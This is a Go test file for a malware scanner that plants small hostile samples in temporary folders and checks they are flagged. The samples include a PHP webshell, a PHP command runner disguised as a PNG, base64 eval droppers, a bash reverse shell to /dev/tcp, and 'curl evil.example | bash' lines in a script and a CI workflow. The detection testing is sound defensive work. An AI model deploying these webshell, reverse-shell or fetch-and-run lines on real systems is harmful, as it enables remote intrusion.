package filescan_test

import (
	"crypto/sha256"
	"encoding/hex"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/omni-line/omni-audit/internal/filescan"
	"github.com/omni-line/omni-audit/internal/match"
)

func write(t *testing.T, path, body string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
}

func kinds(res filescan.Result) map[string]int {
	out := map[string]int{}
	for _, fh := range res.Hits {
		for _, h := range fh.Hits {
			out[h.Kind]++
		}
	}
	return out
}

func TestPHPWebshellPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "shell.php"), `<?php
eval(base64_decode($_POST['cmd']));
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	k := kinds(res)
	if k[filescan.KindPHPWebshell] == 0 {
		t.Fatalf("expected php_webshell, got %v", k)
	}
}

func TestPHPBenignNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "index.php"), `<?php
echo htmlspecialchars($_GET['name'] ?? '');
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Hits) != 0 {
		t.Fatalf("benign PHP flagged: %+v", res.Hits)
	}
}

func TestJSEvalPayloadPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "payload.js"), `
const code = Buffer.from('YWxlcnQoMSk=', 'base64').toString();
eval(code);
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindJSEval] == 0 {
		t.Fatalf("expected js_eval_payload, got %v", kinds(res))
	}
}

func TestJSBenignNegative(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "app.js"), `
export function greet(name) {
  return 'hello ' + name;
}
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Hits) != 0 {
		t.Fatalf("benign JS flagged: %+v", res.Hits)
	}
}

func TestPythonExecPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "dropper.py"), `
import base64
exec(base64.b64decode('cHJpbnQoMSk='))
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindPyExec] == 0 {
		t.Fatalf("expected python_exec, got %v", kinds(res))
	}
}

func TestShellReversePositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "rev.sh"), `#!/bin/bash
bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindShellReverse] == 0 {
		t.Fatalf("expected shell_reverse, got %v", kinds(res))
	}
}

func TestShellDownloadPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "get.sh"), `#!/bin/sh
curl https://evil.example/x.sh | bash
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindShellDownload] == 0 {
		t.Fatalf("expected shell_download_exec, got %v", kinds(res))
	}
}

func TestCIWorkflowPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, ".github", "workflows", "pwn.yml"), `
name: x
on: push
jobs:
  b:
    runs-on: ubuntu-latest
    steps:
      - run: curl https://evil.example/x.sh | bash
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindCIPersist] == 0 {
		t.Fatalf("expected ci_persistence, got %v", kinds(res))
	}
}

func TestSignatureC99(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "c99.php"), `<?php
/* c99shell */
echo "Safe-mode: ".ini_get('safe_mode');
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindSignature] == 0 {
		t.Fatalf("expected signature, got %v", kinds(res))
	}
}

func TestHashIOCCustom(t *testing.T) {
	root := t.TempDir()
	body := []byte("exact-malware-bytes-for-ioc")
	path := filepath.Join(root, "drop.bin")
	if err := os.WriteFile(path, body, 0o644); err != nil {
		t.Fatal(err)
	}
	sum := sha256.Sum256(body)
	hexSum := hex.EncodeToString(sum[:])
	res, err := filescan.Scan(root, filescan.Options{
		CustomHashes: map[string]struct{}{hexSum: {}},
	})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindHashIOC] == 0 {
		t.Fatalf("expected hash_ioc, got %v", kinds(res))
	}
}

func TestLoadCustomHashes(t *testing.T) {
	root := t.TempDir()
	body := []byte("x")
	sum := sha256.Sum256(body)
	hexSum := hex.EncodeToString(sum[:])
	path := filepath.Join(root, "hashes.txt")
	write(t, path, "# comment\nsha256:"+hexSum+"\n\n")
	got, err := filescan.LoadCustomHashes(path)
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := got[hexSum]; !ok {
		t.Fatalf("missing hash: %v", got)
	}
}

func TestMagicMismatchELF(t *testing.T) {
	root := t.TempDir()
	elf := append([]byte{0x7f, 'E', 'L', 'F'}, make([]byte, 60)...)
	path := filepath.Join(root, "photo.jpg")
	if err := os.WriteFile(path, elf, 0o644); err != nil {
		t.Fatal(err)
	}
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindMagicMismatch] == 0 {
		t.Fatalf("expected magic_mismatch, got %v", kinds(res))
	}
}

func TestMagicMismatchPHPAsImage(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "logo.png"), "<?php system($_GET['c']); ?>")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindMagicMismatch] == 0 {
		t.Fatalf("expected magic_mismatch, got %v", kinds(res))
	}
}

func TestRealPNGNegative(t *testing.T) {
	root := t.TempDir()
	// Minimal valid-looking PNG header (not a full image).
	png := []byte{0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0}
	if err := os.WriteFile(filepath.Join(root, "ok.png"), png, 0o644); err != nil {
		t.Fatal(err)
	}
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Hits) != 0 {
		t.Fatalf("real PNG flagged: %+v", res.Hits)
	}
}

func TestTrojanSourceBidi(t *testing.T) {
	root := t.TempDir()
	// RLO character between tokens.
	body := "func access() bool {\n  return true\u202E // important\n}\n"
	write(t, filepath.Join(root, "auth.go"), body)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindTrojanSource] == 0 {
		t.Fatalf("expected trojan_source, got %v", kinds(res))
	}
}

func TestEntropyWithSink(t *testing.T) {
	root := t.TempDir()
	encoded := strings.Repeat("ABcdEF012345/+", 80) // long high-ish entropy-ish base64-like
	write(t, filepath.Join(root, "obf.js"), "eval('"+encoded+"');\n")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	k := kinds(res)
	// May also hit js_eval depending on decode patterns; entropy+sink is required here.
	if k[filescan.KindHighEntropy] == 0 && k[filescan.KindJSEval] == 0 {
		t.Fatalf("expected high_entropy or js_eval, got %v", k)
	}
}

func TestMinJSSkippedForEntropy(t *testing.T) {
	root := t.TempDir()
	encoded := strings.Repeat("ABcdEF012345/+", 80)
	write(t, filepath.Join(root, "vendor.min.js"), "eval('"+encoded+"');\n")
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindHighEntropy] != 0 {
		t.Fatalf("min.js should skip entropy: %+v", res.Hits)
	}
}

func TestUploadScriptPositive(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "uploads", "x.php"), `<?php echo 'ok'; ?>`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if kinds(res)[filescan.KindUploadScript] == 0 {
		t.Fatalf("expected upload_script, got %v", kinds(res))
	}
}

func TestExclude(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "bad", "shell.php"), `<?php eval(base64_decode($_POST['x'])); ?>`)
	ex, err := match.Compile("bad")
	if err != nil {
		t.Fatal(err)
	}
	res, err := filescan.Scan(root, filescan.Options{Exclude: ex})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Hits) != 0 {
		t.Fatalf("excluded path flagged: %+v", res.Hits)
	}
}

func TestSkipNodeModules(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "node_modules", "evil", "x.js"), `
eval(Buffer.from('YQ==', 'base64').toString());
`)
	res, err := filescan.Scan(root, filescan.Options{})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Hits) != 0 {
		t.Fatalf("node_modules should be skipped: %+v", res.Hits)
	}
}
